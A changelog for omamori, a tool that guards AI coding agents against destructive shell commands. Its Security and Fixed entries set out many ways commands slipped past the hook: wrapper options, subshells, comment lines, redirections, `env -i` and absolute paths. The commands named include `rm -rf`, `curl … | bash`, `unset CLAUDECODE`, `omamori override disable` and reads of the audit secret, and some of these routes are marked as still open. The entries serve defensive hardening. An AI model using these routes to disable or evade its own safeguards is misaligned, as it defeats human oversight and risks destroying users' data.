# Changelog

All notable changes to this project will be documented in this file.

The format is based on Keep a Changelog.

## [Unreleased]

### Fixed

- A wrapper option's value that reads like a guarded command is no longer taken for one: a directory given to `env -C` or a prompt given to `sudo -p` can be named `git` or `rm`. ([#613](https://github.com/yottayoshida/omamori/issues/613))
- An expansion that only fills in a value is no longer blocked as an obfuscated command: the value of an option the hook did not know (`sudo --user "${USER}" make`, `env --chdir="${DIR}" make`), or of an assignment written in quotes or with `+=` (`sudo env "A=${B}" make`, `args+=("${x}")`). ([#613](https://github.com/yottayoshida/omamori/issues/613))
- The PATH shim no longer reads the letters of an exclude pattern or a path given to `git clean` as options, so one that holds an `x` is not taken for `-x`. ([#614](https://github.com/yottayoshida/omamori/issues/614))
- `move-to` keeps every file when the destination volume takes the names of two targets for one. On a default macOS volume, moving `a/foo` and `b/Foo` in one command put the second over the first, and the command reported two files moved; two Unicode forms of one name did the same. A folder with such a name replaced the first one if that was empty, and otherwise the command was refused with the first already moved; both are now kept. On 1.6.0 and before. ([#611](https://github.com/yottayoshida/omamori/issues/611))
- `omamori test` no longer reports a failure when a protection is made stricter than the default. With `action = "block"` on the built-in `rm` or `git reset --hard` rule, with a `move-to` rule of your own in place of the built-in `rm` one, or with a rule of your own that also stops a plain `rsync`, the command printed `FAIL` and exited 1. It still does when a command it tries is left without protection, and a `FAIL` line now says what would have passed. ([#610](https://github.com/yottayoshida/omamori/issues/610))
- The advice printed with a blocked command no longer offers `omamori break-glass` for a rule of your own, which takes built-in rules only, but `omamori config disable`. After `omamori config add`, the advice is to run `omamori explain`, which names the rule that catches a command, not `omamori test`, which tries a fixed set of commands. ([#612](https://github.com/yottayoshida/omamori/issues/612))
- `omamori exec` starts the program it is given. Of a path, such as `./tool` or `/opt/x/bin/tool`, it kept only the last part and looked that up in `PATH`: it ran another program of the same name, even when there was no file at the path, or reported that there was none. A program behind a link is now started as the link and not as what it points to, through a shim as well, so the `python` of a virtual environment keeps its environment; when such a program replaces itself with its own name from `PATH`, as a version manager's shim can, the next one there runs. With the shims of two omamori installs in `PATH`, a command runs instead of failing with `unknown subcommand`. And when `omamori exec -- omamori` finds the omamori that is running, it refuses, where it went on to another one later in `PATH`. On 1.6.0 and before. ([#606](https://github.com/yottayoshida/omamori/issues/606))

### Security

- **A command behind a wrapper's options is checked like any other.** The hook strips `sudo`, `env`, `timeout`, `nice`, `exec`, `doas`, `pkexec` and `time` to check the command they run. It did not know every option of theirs that takes a value, and took such a value for the command; the command behind it was then seen by no rule, and by none of the checks on the detector variables, on `PATH` and on omamori's own files — on 1.6.0 and before. Nor was a command there whose name is an expansion; it is blocked as obfuscated, as it already was without the options. The options now stand in one table that a single reader uses everywhere, as the programs themselves read them, and `env` is read both as GNU's and as macOS's would, because the two differ and the text does not say which one runs. The same reading finds a shell that `sudo` or `pkexec` starts at the end of a pipe; and a `zsh` there that is given `--emulate` is no longer taken for one that runs a script. ([#613](https://github.com/yottayoshida/omamori/issues/613), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md))
- **A relative path is looked up in the directory a wrapper runs its command in, as it is after a `cd`.** `env -C` and `sudo -D` move the command they run, and one that named omamori's own files relative to that directory was not refused. ([#613](https://github.com/yottayoshida/omamori/issues/613))
- **More of the ways a command line clears a detector variable or sets `PATH` are checked**: every name given to `unset`, `export -n` and `env -u`, where only the first was read; an assignment to a detector variable, whatever the value, made by `env`, `export`, `declare`, `typeset` or `readonly`; an assignment written `A+=1` or `A[0]=1`, which as a prefix also hid the command after it from the rules; and a `PATH` set through a second wrapper, or by macOS's `env -P`, ahead of a shimmed command. ([#613](https://github.com/yottayoshida/omamori/issues/613))
- **A command's name that starts with a brace range, such as `{a..c}`, is blocked as obfuscated, as one that starts with a brace list is.** So is a wrapper's option when the shell decides which letter it is or how many words it makes, since any word after it could then be the command. An expansion in an option's value, such as `sudo -u "${USER}"`, is not. ([#613](https://github.com/yottayoshida/omamori/issues/613))
- **A built-in rule also catches its command with an option cut short or bundled with others, the way the program itself reads it.** The rules compared the words of a command with a list, and another spelling of the same option matched nothing, in the hook and in the PATH shim — on 1.6.0 and before. A command is now also read for what it does: every way the options and refspecs of `git push` force it, `git clean` except a dry run, a mode that gives everyone read, write and execute however it is written, and the other names `rm` and `rsync` have for an option the rules listed. [How omamori works](docs/how-it-works.md#what-it-blocks) lists them, and what is not read: a git alias, git's configuration, and `git push --force-with-lease`, which is let through on purpose. A rule of your own still matches only the words you write in it, and does not weaken a built-in one that catches the same command. ([#614](https://github.com/yottayoshida/omamori/issues/614))
- **Whether a `git clean` or a `git reset --hard` has nothing to lose is decided from the subcommand git runs and the options that belong to it.** The PATH shim looked for those words anywhere on the line, so it could judge one git command as another and let it run; and it overlooked patterns that make `git clean` remove ignored files, and some of the paths given to it. A regenerable path no longer lets other paths in the same `git clean` through. ([#614](https://github.com/yottayoshida/omamori/issues/614))
- **A config file no longer switches a built-in rule off by changing its action.** With `action = "move-to"` on a built-in rule, which `docs/configuration.md` showed for `rm`, its `destination` was ignored and the rule was then switched off for not having one. `trash` and `stash-then-exec` were also taken on rules that they do not protect with. The only `action` a built-in rule takes is now `block`; any other is ignored with a warning, and the rule stays as it was. The documentation shows how to move files to a directory of your own instead. ([#612](https://github.com/yottayoshida/omamori/issues/612))
- **When a rule of your own and a built-in one catch the same command, yours applies only if it blocks.** A `block` rule of yours now takes effect on `rm -rf` and `git reset --hard`, where the built-in rule went first. A rule of yours with another action does not go before a built-in one any more, whatever the spelling: if a `move-to` rule caught `rm -R` for you on 1.6.0, the command now goes to the Trash, or, below the user's temporary directory, runs. Switch the built-in rule off to keep yours. A break-glass bypass of the built-in rule follows: it does not lift a `block` rule of yours, and it lets through what your other rules caught before. Where two built-in rules catch one command, a bypass now has to name the one for what the command does. The `rule_id` in the audit log is that of the rule that applied. ([#612](https://github.com/yottayoshida/omamori/issues/612))

## [1.6.0] - 2026-12-22

**Summary**: A program handed to an interpreter through a heredoc is no longer read as shell commands when a flag or an argument stands beside the `-` (`python3 -I - "$FILE" <<'PY'`). When the PATH shim catches a recursive `rm` whose targets are all below the user's temporary directory, it lets the `rm` run instead of filling the Trash; the hook still blocks an agent's own `rm -rf`. Two kinds of gap are closed: one regenerable target such as `target/` no longer lets the other paths in the same `rm` through, and a heredoc's body is read as commands again in more of the commands where a shell can run it. The second can block a few ordinary commands on the text they carry, as they were through 1.4.0; the forms are listed under Security. `serde_json` is updated for three advisories, none of which reaches omamori.

### Added

- On macOS, a recursive `rm` caught by a trash rule runs as log-only when everything it removes is below the user's temporary directory (the per-user `/var/folders/…/T` that `mktemp -d` uses), instead of filling the Trash. A process started from an agent session keeps the session's detector variables, so a background helper that cleans up its own `mktemp -d` directory — Codex's update daemon does so on every hourly check — sent each one to the Trash. `/tmp` is not included, `TMPDIR` is not read, and an `rm` rule written to block or move is unaffected. Removals there cannot be recovered from the Trash. ([#616](https://github.com/yottayoshida/omamori/issues/616), [ADR-0026](docs/adr/0026-a-trash-rule-lets-rm-through-inside-the-user-temp-directory.md))

### Fixed

- A regenerable path no longer lets other paths in the same `rm` through. Layer 1 downgraded the whole command to log-only when one target was regenerable (`rm -rf target/ important/`), when the regenerable target came after a `--` (`rm -rf important -- target`), when another operand was a lone `-` or started with `-` after the first operand, when `..` followed a link (`target/link/../Documents`), and when `~` was expanded from an agent-set `HOME`. In each case `rm` then removed a path outside the regenerable one for good. The downgrade is now decided on every operand `rm` itself reads, at the place it resolves to. ([#616](https://github.com/yottayoshida/omamori/issues/616))
- An `rm` is no longer downgraded when the working directory cannot be resolved, including an absolute regenerable target.
- For an `rm`, the shim no longer prints the warning "regenerable pattern matched (…) but path could not be resolved": every outcome that is not let through now gives the same reason, so the warning does not fire on each ordinary `rm -rf` that this change judges. Other rules print it as before.
- **A program given to an interpreter through a heredoc is no longer read as shell commands when a flag or an argument stands beside the `-`.** `python3 -I - "$FILE" <<'PY'` had each line of its Python checked as a command, so a line whose first word held `${`, `$'` or `$"`, or began with a `{…,…}`, was blocked as an obfuscated command (`print(f"${x}")`, a docstring that mentions `${X}`, a dict written without spaces), and a line that read `git push --force` as a force push; `python3 - <<'PY'` was not, unless a redirect was written apart from its target (`python3 <<'PY' > out.txt`). The body is now set aside when `-` comes after nothing but listed flags that take no value (`python3 -I -B`, `node --input-type=module`), whatever follows the `-`, and the delimiter is quoted; a redirect is no argument, however it is written. `-c`, `-m`, `-e`, a script name or any other option before the `-` leaves the body read as commands, as before. ([#585](https://github.com/yottayoshida/omamori/issues/585), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md))
- `omamori test` reports the unknown-path row as not checked, instead of failing, when it runs inside the user's temporary directory and the sample path exists there.

### Security

- **A heredoc body is read as commands again in more of the commands where a shell can run it.** Since 1.5.0 the hook sets a heredoc's body aside when a program such as `cat` takes it as data. It could be wrong about which program that is: it took a quoted operator, or one inside a substitution, for the end of a command, and a wrapper's option value, or a word behind an unquoted variable, for the program, and a quoted `>` for a redirect. And about what happens to the body: it did not count a redirect, an assignment or a second heredoc that runs a command, a loop written `for((…))` or in zsh's own forms, a name that `hash` had changed, an editor that `git commit` or `gh … --editor` starts, an option of `yq` that the shell puts together from braces, or the `#!` of a `perl` program. In each case a shell could run a body the rules had not seen. **A few ordinary commands can now be blocked on their text, as they were through 1.4.0** — a body with a guarded command on a line of its own, written, for example, with an option on the wrapper (`sudo -u x tee f <<'EOF'`), an unquoted variable in the reader's path (`$VENV/bin/python3 - <<'PY'`), a redirect after the `<<` together with a parenthesis or a substitution (`cat <<'EOF' > "$(date +%F).md"`; before the `<<` they may stand), an option of `git commit` outside a short list, a `gh pr`, `issue` or `release` command not told to read its input by `-F`, `--body-file` or `--notes-file`, a `yq` expression with a `{`, or a `perl` program under an unquoted delimiter; or, anywhere in the same command, the word `hash`, a `[[ … ]]` with a `#` outside quotes, or an argument that begins with `[[` (`grep [[:space:]] f`). What a body is still not checked for is in [SECURITY.md](SECURITY.md). ([#585](https://github.com/yottayoshida/omamori/issues/585), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md))
- **A `#` inside nested quotes no longer hides the rest of its line when a heredoc or a comment comes before it.** The hook escapes a `#` that the shell reads as part of a word, so that its word splitter does not take it for a comment. After a heredoc it had set aside it stopped doing so, and after a comment that held an apostrophe it lost its place among the quotes; the commands after such a `#` on its line were then not checked. ([#585](https://github.com/yottayoshida/omamori/issues/585), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md))
- **`serde_json` 1.0.157**, for [RUSTSEC-2026-0649](https://rustsec.org/advisories/RUSTSEC-2026-0649.html), [RUSTSEC-2026-0650](https://rustsec.org/advisories/RUSTSEC-2026-0650.html) and [RUSTSEC-2026-0659](https://rustsec.org/advisories/RUSTSEC-2026-0659.html). None of the three reaches omamori, `1.5.0` included: it builds `serde_json` without the `raw_value` feature and reads no map with `bool` keys. The update is for the dependency audit in CI.

## [1.5.0] - 2026-10-17

**Summary**: A shell command can no longer edit omamori's own files or read its audit key: the hook now reads where a Bash command writes and which of its words name the audit secret, as it already did for Claude Code's file tools. Commands the hook used to read past are checked like any other — after `time` or a reserved word, inside a subshell, behind a redirection, after a comment line, beside a pipe into a shell — while a heredoc that only writes data no longer trips the rules on its text. `audit verify`, `report` and `doctor` no longer lose a guarded command's audit entry while they walk the log, and `doctor` and `status` report an audit log that cannot be written.

### Fixed
- **The unit tests for `[structural] action = "block"` and for a corrupt config now read the config they write** ([#463](https://github.com/yottayoshida/omamori/issues/463)). The helper that writes their `config.toml` left it at the umask default, and on Unix the loader accepts only `0600`, so under the usual umask both loads were marked degraded — which blocks structural commands as well — and the tests passed without reading the file: removing the branch that implements `action = "block"` left the unit test green. The helper now sets `0600`, and each test checks that the load went the way it means to: cleanly for `action = "block"`, on a syntax error for the corrupt file. Since 0.16.0 an integration test has failed without that branch; from 0.11.2, when the unit test was added, until then, no test did. The two tests had also been the only ones to show that a config with open permissions blocks structural commands; that is now tested on its own, and the permissions test checks that such a load is degraded and its settings are not applied. Across the whole suite, a config now falls back to the defaults on its permissions only in the tests that are about insecure permissions.
- **`doctor` and `status` report an audit log that cannot be written — `doctor` also when the data directory is a dangling symlink** ([#486](https://github.com/yottayoshida/omamori/issues/486)). In both states every append fails and the PATH shim's warning says to run `omamori doctor`, which said nothing. Its writability check probed only the log's directory: an existing log the writer cannot open — mode `0400`, owned by another user, itself a symlink — went unexamined, and with the default `audit.path` under a `~/.local/share/omamori` that links to nothing (the target is never created), the probe followed the link with `Path::exists()`, read it as absent, and tested the directory above, where a write succeeds. The check now opens an existing log the way the writer does, as `break-glass`'s consent prompt already did, and otherwise stops at the first path that is there in any form, link included. Both states now show the headline's "Risk signals below need attention." and the section's "audit log: not writable" line, and `doctor --json` sets `needs_attention`. `status`, which had opened the log the same way and not looked at the answer, said `[ok] Layer 3 (audit) N entries` for a read-only log; it now says `[warn]`, that the log is not writable and appends fail, with the reason. A writable log, a link to a directory that exists, and a data directory not created yet read as before. Exit codes are unchanged.
- **A block message no longer tells the AI agent to run a command omamori refuses it** ([#393](https://github.com/yottayoshida/omamori/issues/393)). The hint under a blocked shell command said `run omamori explain -- <command> for details` and, for a rule block, `run omamori break-glass --rule <rule>`. Both are refused in an AI environment, and the reader who sees the hint first is the agent whose command was just blocked — so it tried them (a Codex session ran the explain hint as written, and was blocked again). Each hint that names one of them now starts `Tell the user:` and says the user can run it in their own terminal, as the input-validation and file-protection hints already did. Every word of the `explain` command that is not plain letters, digits and `_ . / : @ + - ,` is single-quoted, so under a default bash or zsh pasting it runs `explain` and nothing else (a user's own global alias on a plain word is outside this); before, `curl … | bash` was embedded as is and a pasted hint piped `explain`'s output into `bash`. The command is not embedded — the hint shows `omamori explain -- <the command>` — when quoting would make `explain` read it differently from the hook (`$'rm' …`), when it holds a backtick, or, in a hook block, when it holds non-ASCII characters, which the hook's parser does not carry through intact (#586); the PATH shim builds the command from the arguments it received, so it embeds those as they are. The break-glass line is no longer offered for the eight `omamori-*-block` rules, which break-glass cannot lift, and a block because an active bypass could not be audited under `[audit] strict = true` now says that instead of pointing at `explain`, which reports the rule as bypassed. The block reason for `audit key rotate` no longer tells its reader to run the rotation in a plain terminal; it says only the user can. The same goes for five more places an agent can see that name a command refused to it: the text shown when a protected file is refused (`omamori config`), `omamori init` on an existing config and the warning for a config that does not parse (`init --force`), the warning for a core rule disabled in `config.toml` (`override disable`), and the hook version-drift note in `doctor` and `status` (`doctor --fix`).
- **A guarded command's audit entry is no longer lost while a verdict is being computed** ([#579](https://github.com/yottayoshida/omamori/issues/579)). `audit verify`, `report`, `report --json`, `doctor` and `doctor --json` walk the whole audit log to compute the chain's status, and held the log's shared lock for the whole walk. An `append()` arriving meanwhile waited 0.5 s and gave up: the entry was not recorded, and under `[audit] strict = true` the command it belonged to was refused. On a 6.4-million-line log that window was about 20 seconds, and a CI job or a scheduled `doctor --json` opened it on every run. The walk now holds the lock only to note where the log ends and to confirm it afterwards, and walks up to the end it noted; an entry appended during the walk is recorded, and is checked by the next run. The verdict is unchanged for the log as it stood when the walk began: the tail is compared with the high-water-mark noted under the lock, not with one an append raised meanwhile. Where a release through 1.2.2 shares the store and prunes the log in place during the walk, verification starts over holding the lock for the whole walk, as before; if it cannot have the lock to confirm the end, because such a prune is holding it, the run reports that it could not lock the log. A prune whose copy finishes while `audit verify` walks can now publish instead of being thrown away. When the mark is missing or unusable and the log or the mark changed during the walk, `audit verify` writes none and says so: the end it reached could stand below a mark written meanwhile. See [ADR-0019](docs/adr/0019-a-verdict-walks-the-log-without-its-lock.md).
- **Writing a file through a heredoc no longer trips the rules on the file's text** ([#585](https://github.com/yottayoshida/omamori/issues/585)). The hook read a heredoc's body as lines of commands, so `cat > notes.md <<'EOF'` whose text held `git push --force`, `rm -rf …` or `unset CLAUDECODE` on a line of its own was blocked, and an ANSI-C quoted string at the start of a body line was blocked as an obfuscated command. A body is now set aside when the hook is certain it is data: a plain delimiter, closed, outside every quote, substitution and comment, read by `cat`, `tee`, `jq`, `yq`, `grep`, `wc`, an interpreter given the body as its program, or a listed `git`/`gh` subcommand, with nothing carrying the reader's output onward. Every other body is read as commands, as before — a shell's (`bash <<EOF`, `sudo -s`, `su`), one piped or substituted onward, one whose reader can run its input (`awk`, `sed`, `sort`, `sqlite3`), and every body of a command with a `<<` the hook cannot place with certainty. Nothing that was blocked for what a shell would run is let through. The hook also no longer turns non-ASCII text in a command into Latin-1 before splitting it, and no longer splits at an operator inside an ANSI-C quoted string. See SECURITY.md → Heredoc bodies and [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md).
- **A comment line no longer hides the commands after it from the hook** ([#585](https://github.com/yottayoshida/omamori/issues/585)). The hook turned every newline into a separator before splitting the command into words, and the splitter reads a `#` at the start of a word as a comment running to the end of its input. So in a multi-line command, everything after a comment line went unchecked: `# update the remote` on one line and `git push --force` on the next was allowed, as was `unset CLAUDECODE` after a comment, and a `#` inside backquotes or an ANSI-C quoted string did the same. A comment now ends at its line, and a `#` the shell reads inside a word is kept in it. **Commands that were allowed because a comment stood before them are now blocked, as they would be on their own.** Where the hook cannot follow how the shell reads a command, a `#` can still hide the rest of its own line, as before, but no line after it. See SECURITY.md → Comments and ADR-0020.
- **A pipe into a shell or a long command no longer lets the rest of the command past the rules** ([#585](https://github.com/yottayoshida/omamori/issues/585), [#586](https://github.com/yottayoshida/omamori/issues/586)). When the hook met a structural finding — a pipe into a shell, text it could not split into words, more than 20 segments or 1,000 words — it stopped reading, and under the default `[structural] action = "materialize"` allowed the whole command with a staging receipt, unchecked by any rule. `git push --force; curl … | bash` was allowed, and so was `omamori override disable …` placed behind a pipe into a shell or twenty-one `true;` segments, which let an agent turn off a core rule. The rules now see every part of a command first, and the structural finding decides only a command no rule blocks. The limits are raised to 2,000 segments and 20,000 words, counted over the whole command, and a command past them is blocked rather than materialized; under `[structural] action = "block"` a command of 21 to 2,000 segments that no rule blocks is now allowed, where it was blocked unread. **Commands that were materialized while holding a rule match, a `bash -c "$(…)"` that is blocked on its own, or an `unset CLAUDECODE` and the like that Phase 1B blocks, are now blocked, as their parts would be on their own.** Measured on 500 real materialized commands: 494 unchanged, 6 blocked — two for an `rm -rf` they ran, three for a `bash -c` running a command substitution, and one for an `rm -rf` in a heredoc body whose end the hook could not be sure of, read as commands as it is in a command that splits. See SECURITY.md → Structural findings and the rules.
- **A command inside a subshell is checked like any other.** The hook read `(omamori` as one word, so `(omamori override disable …)`, `( rm -rf … )`, `true && (…)`, `(unset CLAUDECODE; …)` and `curl … | (bash)` passed every check — on 1.4.0 too. A subshell's parentheses are now separated from the words they touch and skipped, so what is inside gets the verdict it gets on its own; that includes `then(…)` and `((cmd); …)`, which bash reads as nested subshells when it is no arithmetic. The parentheses of `$( … )`, `<( … )`, `$(( … ))`, `x=( … )`, `f()`, `[[ … ]]` and `(( … ))` arithmetic stay in their words. An assignment whose value is a `$( … )` or `$(( … ))` with a space inside is read to its end: `n=$(( ${a} + 1 ))` was blocked as an obfuscated command, and is now allowed.
- **A command after `time` or a reserved word is checked like any other** ([#586](https://github.com/yottayoshida/omamori/issues/586)). The hook took a command's first word for its name, so after `time`, `!`, `{`, `if`, `then`, `elif`, `else`, `while`, `until` or `do` the rules, the detector-variable checks, the obfuscation check and the pipe-into-a-shell check read that word as the command and passed it: `time omamori override disable …`, `if true; then unset CLAUDECODE; fi` and `curl … | time bash` were allowed. `time` (with `-p`, and `/usr/bin/time` with its flags) is now stripped like `sudo` or `nohup`, and a reserved word at a command's head is skipped, so what follows gets the verdict it gets on its own. A pipe into a shell behind `time` is recorded with `wrapper_kind: "time"`. A reserved word or `time` that is an argument (`echo if …`) is read as before.
- **A redirection between a command and its arguments no longer moves the words the rules read** ([#586](https://github.com/yottayoshida/omamori/issues/586)). `omamori 2>/dev/null override disable …` was allowed while `omamori override disable …` was blocked, and so were the same with `>/dev/null` written against the program name, `<&-`, `>|`, a quoted target, a here-string or a heredoc operator, a process substitution as the target, zsh's `>!`, `>>|` and `&>!`, `env 2>/dev/null -i omamori …`, `timeout 2>/dev/null 5 rm -rf …`, `unset 2>/dev/null CLAUDECODE`, and a redirection ahead of the command (`10>/dev/null omamori …`, `2>/dev/null unset CLAUDECODE`). The hook now also reads each command with its redirections at its end and takes the stricter verdict. `>|` and `<&` are read as redirections: `echo x >| bash` writes a file named `bash` and is no longer read as a pipe into a shell. See SECURITY.md → Redirections.

### Security
- **A shell command that names the audit secret is blocked** ([#577](https://github.com/yottayoshida/omamori/issues/577)). `cat`, `xxd`, `base64 <`, `cp`, `tar` and any other program are refused when a word of the command names the secret or the directory holding it — an option's value and what `<` reads included, through globs (`cat ~/.l*/share/omamori/*`) and from inside that directory (`cd ~/.local/share/omamori && cat *`). Readers are unbounded, so the command is judged by what it names, not by its program. Commands that only read names (`ls`, `stat`, `test`, `realpath` and the like) pass when called by that bare name and nothing in the command pipes or writes their output on or redefines them, and a word that only looks like the secret's name (`grep -rn audit-secret src/`) passes unless such a file exists. On 1.4.0 every shell read of the secret was allowed, though SECURITY.md's Defense Boundary listed the secret as protected at the hook. See SECURITY.md → What Names the Audit Secret.
- **A shell command that writes omamori's own files is blocked** ([#577](https://github.com/yottayoshida/omamori/issues/577)). **Newly refused while an AI environment is detected**: a redirection into a protected file (`echo x >> ~/.config/omamori/config.toml`, `> ~/.claude/settings.json`), `sed -i`, `perl -i` or `yq -i` on one, `tee` to one, `cp`, `install` or `rsync` onto one, `mv`, `ln`, `rm`, `chmod`, `touch` and the like of one or of a directory holding one (`mv ~/.config/omamori x`, `chmod -R 000 ~/.config`), `dd of=`, `curl -o`, `wget -O`, and a `find -delete` or `xargs rm` that reaches one. It is the editor tools' list, so a protected name is protected wherever it lies — `.claude/settings.json` in any project, `audit.jsonl`, anything under `~/.omamori`. From v0.10.4, which removed the substring patterns, through 1.4.0 nothing looked at a shell command's write targets, though SECURITY.md said the hooks blocked them. Mentioning a path is not writing it: `cat`, `grep`, `git commit -m '… settings.json'`, a `sed` expression that contains a path and a `cp` from a protected file pass. A relative path is resolved against the hook's directory, the input's `cwd` and each `cd` before it. A command a rule blocks is reported by that rule as before, and break-glass does not lift this check. SECURITY.md → What a Shell Write Is lists what is not recognised. See [ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md).
- **SECURITY.md records not zeroizing key material as a decision, because clearing it would not move the boundary** ([#475](https://github.com/yottayoshida/omamori/issues/475)). Through 1.4.0 it listed the uncleared key buffers as a residual of the 1.0 gate, "worth doing as hardening". They stay uncleared ([ADR-0025](docs/adr/0025-key-material-is-not-zeroized.md)): anything that can read an omamori process's memory as the same OS user can read `audit-secret` off the disk. Clearing omamori's own buffers would not leave memory free of key material either — on every HMAC the implementation omamori uses copies the key into a 64-byte block and drops it, the key XOR a constant, without clearing it, and `hmac` 0.13 does the same. Nothing in omamori's behaviour changes.
- **An agent's `Write` or `Edit` through a symlinked data directory's target is blocked** ([#486](https://github.com/yottayoshida/omamori/issues/486)). The hook protected the data directory by its spelling, `.local/share/omamori`. With that directory a symlink — to another volume or a synced folder, say — the same files named through the link's target passed: `break-glass.json`, `staging/` and the heartbeat, which are protected by location rather than by file name (the audit key and log are matched by name and were blocked). The hook now also protects everything under the location `~/.local/share/omamori` resolves to, following links one component at a time and comparing the part that exists by device and inode, so a location that does not exist yet — a dangling link, or `~/.local/share` itself a link before omamori has created its directory — is covered too. The part that exists is recognised under any spelling that reaches it, such as a macOS firmlink under `/System/Volumes/Data` or a name in another Unicode normalization; a part not created yet is compared as spelled, ignoring case only. Such a block reports the matched pattern `.local/share/omamori` as before, with the line `matched: inside the resolved location of '.local/share/omamori'`. A symlinked data directory is otherwise used as it is, neither refused nor warned about; SECURITY.md records the decision and [ADR-0024](docs/adr/0024-a-symlinked-data-directory-is-used-and-protected-where-it-points.md) the reasons. Point such a link at a directory only omamori uses: everything under its target is protected from the agent's file tools.
- **SECURITY.md and CONTRACT G-1 and G-5 name the shapes in which the hook matches no rule against a command** ([#586](https://github.com/yottayoshida/omamori/issues/586), [#593](https://github.com/yottayoshida/omamori/issues/593)). The hook matches no rule against a command behind a launcher it does not look inside (such as `xargs`, `parallel`, `find -exec`, `env -S`, a `$(…)` or backtick argument, `tcsh -c`, `su -c`, and interpreters such as `perl -e`, out of scope since #74). With `env -i`, which removes the variables the CLI's own guard reads, that lets `omamori override disable …` through; with a destructive command called by absolute path, which the PATH shim never sees, it lets `/bin/rm -rf …` through. Not fixed in this release.
- **SECURITY.md records not pinning the self-protection rules' verb position as a decision** ([#395](https://github.com/yottayoshida/omamori/issues/395)). A guarded verb is matched anywhere after the subcommand, so `omamori config list add`, `omamori config validate add` and `omamori audit show --rule key --action rotate` are refused — an over-block, never a bypass. Pinning it would change the matching every rule goes through, where a mistake could turn some other rule's block into an allow, to narrow over-blocks nobody hits; a subcommand that takes one of these words as an argument is the reason to reopen it.
- **The audit log's `detection_layer` keeps its `:{wrapper}` suffix, with no sunset** ([#459](https://github.com/yottayoshida/omamori/issues/459), [ADR-0022](docs/adr/0022-detection-layer-keeps-its-wrapper-suffix.md)). Since 0.16.0 (`CHAIN_VERSION` 2) the same wrapper name is also in the hash-protected `wrapper_kind` field, but on `chain_version: 1` entries — never rewritten — the suffix is the only protected copy, so readers keep reading it; dropping it from new entries would remove nothing and give consumers a second shape. Nothing in omamori's output changes.

## [1.4.0] - 2026-10-10

**Summary**: In Claude Code every tool call reaches omamori's hook again, so an agent's `Edit` or `Write` to omamori's own files — its config, the audit log and key, the Claude Code settings that hold its hook — is refused, as the documents said it was; since v0.9.7 only `Bash` reached the hook. The installed hook is rewritten the next time a shim runs, and a Claude Code session that is already running keeps the old one until it is restarted. The audit surfaces now agree on what a removed or emptied log is, keyring problems are reported whatever the verdict, each key-store warning is throttled on its own, and `doctor --json` carries the risk signals the human report points at.

### Added
- **`doctor --json` reports the risk signals the human report points at** ([#509](https://github.com/yottayoshida/omamori/issues/509)). Since #474 `doctor` has printed "Risk signals below need attention." under its headline when the audit store holds something to act on, and `--json` carried nothing of it, so a consumer running `doctor` in CI saw a store whose chain was broken exactly as it saw a healthy one. `summary.risk_signals` now holds `needs_attention` — true exactly when that line is printed — and `chain_status`, the same value `report --json` gives, path-free; it is `null` where the human report has no risk section (the config could not be loaded). Under `--fix --json` the value is the one `doctor` would print run after the repair. The exit code is unchanged: it reports the installation, and its three values are frozen by the contract. `doctor --json` now verifies the audit chain the way `doctor` does, so it takes as long on a large log — and, like `doctor`, `report` and `audit verify`, holds the log's shared lock while it walks: an append arriving meanwhile waits 0.5 s and gives up, unrecorded (refused under `[audit] strict`). That cost is tracked in [#579](https://github.com/yottayoshida/omamori/issues/579); a CI job or a scheduled `doctor --json` on a machine where guarded commands run should expect it.

### Fixed
- **`audit show` and `audit unknown` say "no entries recorded yet" only when nothing was** ([#509](https://github.com/yottayoshida/omamori/issues/509)). They mapped every failure to find the log to that sentence and exit 0 — including a log removed from a store that had written one (its high-water-mark sidecar still beside it) and an unresolvable `HOME` — while `audit verify` reported the first as "the audit log is gone" and both as cannot-verify, and `report --json` as `inaccessible`. They now decide whether the log is missing through the same test `verify` uses: a store that was never written is still quiet, and a log that cannot be opened — removed, a symlink, unreadable, or no resolvable path — is `omamori audit show: cannot read the audit log — <reason>` with exit 1. `status` gave the removed log `[ok] … log created on first event`; it now reports it under `[warn]` with the same reason, through a field of its own, so `break-glass`'s consent prompt — which reads a log it cannot open as "the bypass will not be recorded" — keeps saying, correctly, that the next append recreates the log and records. `report --json` is unchanged; the `inaccessible` states it reports are now pinned by tests that go through a real store for eight kinds (`log_missing`, `log_symlink`, `log_unreadable`, `path_unresolved`, `secret_symlink`, `secret_unreadable`, `active_key_missing`, `rotation_interrupted`), including the path-freeness of the five whose reason names a file; `log_lock` and `log_read` are not reproduced by a test.
- **A log emptied in place is reported as a cut tail** ([#509](https://github.com/yottayoshida/omamori/issues/509)). Removing every entry by truncating the file (`: > audit.jsonl`), with the high-water-mark sidecar left beside it, read as healthy on every surface: `audit verify` said "no entries to verify" and exited 0, `report --json` said `intact`, `doctor` was quiet and `status` said "log created on first event" — while deleting the file was reported. With no entry to compare, the comparison against the mark was skipped. A log holding no chain entry beside a mark is now the tail cut to nothing: `audit verify` says so and exits 3, `report --json` says `truncated` and `doctor` prints its risk line — also when the key store cannot be used, which halts verification before the first line and used to skip the check the same way, and with a mark that cannot be read, which is now reported (exit 3) instead of "no entries to verify". `status` counts lines and never walks the chain: it reports the log under `[warn]` when the file holds no line — emptied with `: >` or `echo >` alike. A walk halted at a line that states no end keeps its documented skip (exit 4 at an unrecognized `chain_version`).
- **Keyring problems are reported whatever the verdict** ([#509](https://github.com/yottayoshida/omamori/issues/509)). `audit verify` and `doctor` say when a retired key cannot be read — the chain may be intact while that key's entries cannot be checked — but only when verification returned a result that kept the keyring. A log that could not be opened (an error verdict), and a key store judged unusable after the ring was read (an interrupted rotation, a missing or unreadable active key), dropped the warning, so it surfaced only after the louder fault was fixed. It now travels with every verdict reached after the keyring was read, on `audit verify`, `doctor` and the human `omamori report`; a fault that stops the keyring before it opens the retired keys — an unlistable key directory, an epoch record that states no epoch, a symlinked secret — still hides what lies behind it until it is repaired. `report --json` is unchanged (it never carried these). For Rust callers, `VerifyResult::keyring_warnings` is now filled on an `Ok` that carries a key-store failure too, and `verify_chain_reporting` returns the result together with the warnings, so they survive an error result too.
